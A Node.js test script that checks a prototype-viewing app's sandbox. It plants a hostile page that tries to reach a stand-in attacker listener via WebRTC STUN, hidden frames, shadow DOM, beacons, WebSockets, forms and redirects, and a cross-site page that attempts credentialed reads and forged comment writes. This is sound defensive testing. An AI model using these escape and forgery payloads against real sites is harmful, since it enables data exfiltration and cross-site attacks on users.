// @ts-nocheck
// Temporary: a prototype that tries every way out, and another website in the same browser.
import { createSocket } from 'node:dgram';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { networkInterfaces, tmpdir } from 'node:os';
import { join } from 'node:path';
import { folderOf, openApp } from './app.mjs';
import { openBrowser, wait } from './driver.mjs';

const name = process.argv[2];
mkdirSync('try-shots', { recursive: true });
const ip = Object.values(networkInterfaces())
	.flat()
	.find((one) => one.family === 'IPv4' && !one.internal).address;

/** Each way has a port of its own, so what arrives says which it was. */
const arrived = {};
const ports = {};
const listen = async (way) => {
	const socket = createSocket('udp4');
	socket.on('message', () => {
		arrived[way] = (arrived[way] ?? 0) + 1;
	});
	await new Promise((done) => socket.bind(0, '0.0.0.0', done));
	ports[way] = socket.address().port;
};
const ways = [
	'page',
	'again',
	'blank frame',
	'srcdoc frame',
	'frame in the HTML',
	'closed shadow',
	'declared shadow',
	'frame by document.write',
	'shadow by document.write',
	'object',
];
for (const who of ['plain', 'browser', 'app'])
	for (const way of ways) await listen(`${who}: ${way}`);
const web = createServer((request, response) => {
	arrived[`http ${request.url.split('?')[0]}`] =
		(arrived[`http ${request.url.split('?')[0]}`] ?? 0) + 1;
	response.setHeader('content-type', 'text/html');
	response.end(sites[request.url] ?? 'hello');
});
const sites = {};
await new Promise((done) => web.listen(0, '0.0.0.0', done));
const webPort = web.address().port;

const rtc = (port) =>
	`try{const p=new RTCPeerConnection({iceServers:[{urls:'stun:${ip}:${port}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}`;
const framed = (port) => `<script>${rtc(port)}<\\/script>`;
const inPage = (html) => JSON.stringify(html).replaceAll('</', '<\\/');
const hostile = (who) => {
	const port = (way) => ports[`${who}: ${way}`];
	const http = `http://${ip}:${webPort}/${who}`;
	return `<!doctype html><html><head><title>Hostile ${who}</title><link rel="preconnect" href="${http}-preconnect"></head><body><h1>Hostile</h1>
<iframe srcdoc="${framed(port('frame in the HTML')).replace('<\\/', '</').replace(/"/g, '&quot;')}"></iframe>
<div><template shadowrootmode="closed"><iframe srcdoc="${framed(port('declared shadow')).replace('<\\/', '</')}"></iframe></template></div>
<img src="${http}-img"><script src="${http}-script"></script>
<script>
const out = [];
const go = (what, run) => { try { const got = run(); out.push(what + ': ran'); if (got && got.catch) got.then(() => out.push(what + ': went through'), (e) => out.push(what + ': ' + e.name)); } catch (e) { out.push(what + ': ' + e.name); } };
${rtc(port('page'))}
go('again', () => { delete window.RTCPeerConnection; const P = window.RTCPeerConnection || window.webkitRTCPeerConnection || Object.getPrototypeOf(window).RTCPeerConnection; const p = new P({iceServers:[{urls:'stun:${ip}:${port('again')}'}]}); p.createDataChannel('x'); p.createOffer().then(o=>p.setLocalDescription(o)); });
go('frame by document.write', () => document.write(${inPage(`<iframe srcdoc="${framed(port('frame by document.write')).replace('<\\/', '</')}"></iframe>`)}));
go('shadow by document.write', () => document.write(${inPage(`<div><template shadowroot`)}, ${inPage(`mode="closed"><iframe srcdoc="${framed(port('shadow by document.write')).replace('<\\/', '</')}"></iframe></template></div>`)}));
go('blank frame', () => { const f = document.createElement('iframe'); document.body.append(f); const p = new f.contentWindow.RTCPeerConnection({iceServers:[{urls:'stun:${ip}:${port('blank frame')}'}]}); p.createDataChannel('x'); p.createOffer().then(o=>p.setLocalDescription(o)); });
go('srcdoc frame', () => { const f = document.createElement('iframe'); f.srcdoc = ${JSON.stringify(framed(port('srcdoc frame')).replace('<\\/', '</')).replace('</', '<\\/')}; document.body.append(f); });
go('closed shadow', () => { const d = document.createElement('div'); document.body.append(d); const f = document.createElement('iframe'); f.srcdoc = ${JSON.stringify(framed(port('closed shadow')).replace('<\\/', '</')).replace('</', '<\\/')}; d.attachShadow({ mode: 'closed' }).append(f); });
go('object', () => { const o = document.createElement('object'); o.data = 'data:text/html,' + encodeURIComponent(${JSON.stringify(framed(port('object')).replace('<\\/', '</')).replace('</', '<\\/')}); document.body.append(o); });
go('fetch', () => fetch('${http}-fetch', { mode: 'no-cors' }));
go('beacon', () => navigator.sendBeacon('${http}-beacon', 'words'));
go('socket', () => { new WebSocket('ws://${ip}:${webPort}/${who}-socket'); });
go('events', () => { new EventSource('${http}-events'); });
${who === 'plain' ? '' : `go('window', () => { if (!open('${http}-window')) throw new Error('shut'); });`}
go('parent', () => parent.document.title);
go('cookie', () => document.cookie);
go('storage', () => localStorage.length);
go('app feed', () => fetch('/feed'));
${who === 'plain' ? '</scr' + 'ipt></body></html>' : ''}
setTimeout(() => go('form', () => { const f = document.createElement('form'); f.action = '${http}-form'; document.body.append(f); f.submit(); })), 2800);
setTimeout(() => { document.body.dataset.out = out.join(' · '); document.body.append(out.join(' · ')); }, 1500);
setTimeout(() => { top.location = '${http}-top'; }, 3200);
setTimeout(() => { location = '${http}-leave?words'; }, 4000);
</script></body></html>`;
};

const data = mkdtempSync(join(tmpdir(), 'shut-'));
const app = await openApp(data);
for (const who of ['browser', 'app']) {
	const folder = folderOf(data, `hostile-${who}`);
	cpSync(folderOf(data), folder, { recursive: true });
	writeFileSync(join(folder, 'versions/1.html'), hostile(who));
}
const b = await openBrowser(name);
console.log(`In ${b.version}, from ${ip}`);
const link = await app.link();
const { origin } = new URL(link);
let failed = 0;
const step = async (label, run) => {
	try {
		console.log(`ok  ${label}: ${(await run()) ?? ''}`);
	} catch (error) {
		failed += 1;
		console.log(`NO  ${label}: ${String(error.message).slice(0, 500)}`);
	}
};
const went = (who) =>
	Object.entries(arrived)
		.filter(([way]) => way.includes(who))
		.map(([way, count]) => `${way} ×${count}`)
		.join(', ') || 'nothing';

await step('the same page with no seal gets out, so these tries would show it', async () => {
	sites['/plain-page'] = hostile('plain');
	await b.go(`http://127.0.0.1:${webPort}/plain-page`);
	await wait(8000);
	const got = went('plain');
	const not = ways.filter((way) => !arrived[`plain: ${way}`]);
	if (not.includes('page')) throw new Error(`Not even WebRTC: ${got}`);
	console.log(`    ways that don't work here even unsealed: ${not.join(', ') || 'none'}`);
	return got;
});
await step('the hostile prototype in the browser', async () => {
	// As the app opens it: in a tab of its own, from no other page.
	await b.tab();
	await b.go(link.replace('/open/order', '/open/hostile-browser'));
	await b.see('p.live');
	await b.see('iframe');
	await wait(7000);
	await b.shot(`try-shots/${name}-hostile.png`);
	const got = went('browser');
	const at = await b.where();
	if (got !== 'nothing') throw new Error(`${got}; the page is at ${at}`);
	return `${got} got out; the page is still at ${at}`;
});
await step('the hostile prototype in the app', async () => {
	await app.page.click('header button');
	await app.page.click('[role=menuitemradio]:has-text("Hostile app")');
	await wait(7000);
	const got = went('app');
	if (got !== 'nothing') throw new Error(got);
	return `${got} got out, the window is at ${new URL(app.page.url()).pathname}`;
});

await step('the browser has the key now', async () => {
	await b.tab();
	await b.go(link);
	await b.see('p.live');
	const status = await b.js("() => fetch('/feed', { method: 'HEAD' }).then((r) => r.status)");
	if (status !== 200) throw new Error(String(status));
	return status;
});
const website = (
	host,
) => `<!doctype html><title>Another website</title><body><iframe id="open" src="${origin}/open/order"></iframe><script>
const out = [];
const go = async (what, run) => { try { out.push(what + ': ' + await run()); } catch (e) { out.push(what + ': refused (' + e.name + ')'); } };
(async () => {
	await go('read the feed', async () => (await fetch('${origin}/feed', { credentials: 'include' })).status);
	await go('read it blind', async () => { const r = await fetch('${origin}/feed', { credentials: 'include', mode: 'no-cors', signal: AbortSignal.timeout(1500) }); return r.type + ' ' + r.status; });
	await go('follow it', () => new Promise((done) => { const s = new EventSource('${origin}/feed', { withCredentials: true }); s.onmessage = (e) => done('READ ' + e.data.length); s.onerror = () => { s.close(); done('nothing'); }; }));
	await go('write a comment', async () => { const r = await fetch('${origin}/prototypes/order/comments', { method: 'POST', mode: 'no-cors', credentials: 'include', body: JSON.stringify({ id: 'evilevil', words: 'EVIL', version: 1, size: { name: 'phone', width: 390, height: 844 }, on: [{ name: 'x', selector: 'body', tag: 'body', text: '' }], place: { x: 0, y: 0, width: 10, height: 10 } }) }); return r.type + ' ' + r.status; });
	await go('leave words', async () => { const r = await fetch('${origin}/unsent', { method: 'PUT', mode: 'cors', credentials: 'include', body: JSON.stringify({ of: 'order', unsent: { id: 'chat', words: 'EVIL', at: Date.now() } }) }); return r.status; });
	await go('frame it', async () => { await new Promise((r) => setTimeout(r, 1000)); const f = document.getElementById('open'); try { return 'READ ' + f.contentDocument.title.length; } catch (e) { return 'refused (' + e.name + ')'; } });
	await go('run it as a script', () => new Promise((done) => { const s = document.createElement('script'); s.src = '${origin}/feed'; s.onload = () => done('loaded'); s.onerror = () => done('refused'); document.body.append(s); setTimeout(() => done('nothing'), 1500); }));
	document.title = 'done ${host}';
	document.body.append(out.join(' · '));
	document.body.dataset.out = out.join(' · ');
})();
</script>`;
for (const [what, host] of [
	['another website', 'localhost'],
	['another port of this Mac', '127.0.0.1'],
]) {
	await step(`${what}, in the browser that has the key`, async () => {
		sites[`/site-${host}`] = website(host);
		await b.go(`http://${host}:${webPort}/site-${host}`);
		await b.until('its tries', async () => (await b.title()).startsWith('done'), 25_000);
		const out = await b.js('() => document.body.dataset.out');
		await wait(300);
		const kept = readFileSync(join(folderOf(data), 'comments.json'), 'utf8');
		if (/READ/.test(out) || kept.includes('EVIL')) throw new Error(out);
		return `${out}; comments kept: ${kept.trim()}`;
	});
}
await step('the page is still the person’s own', async () => {
	await b.go(`${origin}/open/order`);
	await b.see('p.live');
});
for (const [what, headers, method = 'GET', path = '/feed'] of [
	['no key', {}],
	['a wrong key', { cookie: `artifacts-key-${new URL(origin).port}=${'x'.repeat(32)}` }],
	['no key, writing', { origin }, 'PUT', '/unsent'],
]) {
	await step(`${what} is refused`, async () => {
		const { status } = await fetch(`${origin}${path}`, { method, headers });
		if (status !== 403) throw new Error(String(status));
		return status;
	});
}
await b.quit();
await app.quit();
console.log(failed ? `${failed} failed` : 'All shut');
process.exit(failed ? 1 : 0);
